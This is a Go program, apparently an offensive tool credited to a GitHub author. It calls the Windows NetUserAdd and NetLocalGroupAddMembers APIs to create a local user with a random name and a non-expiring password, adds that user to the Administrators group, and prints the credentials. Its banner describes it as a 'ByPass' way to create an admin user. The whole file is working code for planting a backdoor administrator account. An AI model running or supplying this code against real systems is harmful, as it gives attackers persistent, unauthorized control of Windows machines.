package main

import (
	"crypto/rand"
	"fmt"
	"math/big"
	"syscall"
	"time"
	"unsafe"
)

const (
	NERR_Success          = 0
	USER_PRIV_USER        = 1
	UF_SCRIPT             = 1
	UF_DONT_EXPIRE_PASSWD = 0x10000
)

type UserInfo1 struct {
	Name        *uint16
	Password    *uint16
	PasswordAge uint32
	Priv        uint32
	HomeDir     *uint16
	Comment     *uint16
	Flags       uint32
	ScriptPath  *uint16
}

type LocalGroupMembersInfo3 struct {
	DomainAndName *uint16
}

var (
	netapi32                    = syscall.NewLazyDLL("netapi32.dll")
	procNetUserAdd              = netapi32.NewProc("NetUserAdd")
	procNetLocalGroupAddMembers = netapi32.NewProc("NetLocalGroupAddMembers")
)

const (
	alphabet    = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
	digits      = "0123456789"
	punctuation = "!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~"
)

func generateRandomString(length int, chars string) string {
	result := make([]byte, length)
	max := big.NewInt(int64(len(chars)))
	for i := 0; i < length; i++ {
		n, err := rand.Int(rand.Reader, max)
		if err != nil {
			panic(err)
		}
		result[i] = chars[n.Int64()]
	}
	return string(result)
}

func createUser(username, password string) {
	fmt.Println("FFI ByPass Create Admin User")
	fmt.Println("Code By:Tas9er / Github:https://www.github.com/Tas9er")
	fmt.Println("*****************************************************")

	userNamePtr, _ := syscall.UTF16PtrFromString(username)
	passwordPtr, _ := syscall.UTF16PtrFromString(password)

	userInfo := UserInfo1{
		Name:        userNamePtr,
		Password:    passwordPtr,
		PasswordAge: 0,
		Priv:        USER_PRIV_USER,
		HomeDir:     nil,
		Comment:     nil,
		Flags:       UF_SCRIPT | UF_DONT_EXPIRE_PASSWD,
		ScriptPath:  nil,
	}

	var parmErr uint32
	ret, _, _ := procNetUserAdd.Call(
		0,
		uintptr(1),
		uintptr(unsafe.Pointer(&userInfo)),
		uintptr(unsafe.Pointer(&parmErr)),
	)

	if ret == NERR_Success {
		fmt.Printf("[+]Create Success! Username: %s Password: %s\n", username, password)
		time.Sleep(2 * time.Second)
		addUserToGroup(username, "Administrators")
	} else {
		fmt.Println("[-]Create Failed! Please Check Your Permissions!")
	}
}

func addUserToGroup(username, groupname string) {
	userNamePtr, _ := syscall.UTF16PtrFromString(username)
	groupNamePtr, _ := syscall.UTF16PtrFromString(groupname)

	memberInfo := LocalGroupMembersInfo3{
		DomainAndName: userNamePtr,
	}

	ret, _, _ := procNetLocalGroupAddMembers.Call(
		0,
		uintptr(unsafe.Pointer(groupNamePtr)),
		uintptr(3),
		uintptr(unsafe.Pointer(&memberInfo)),
		uintptr(1),
	)

	if ret == NERR_Success {
		fmt.Println("[+]Add Local Group Members Success! Local Group Members: *Administrators")
	} else {
		fmt.Println("[-]Add to Group Failed! Please Check Your Permissions!")
	}
}

func main() {
	username := generateRandomString(11, alphabet+digits)
	password := generateRandomString(18, alphabet+digits+punctuation)
	createUser(username, password)
}
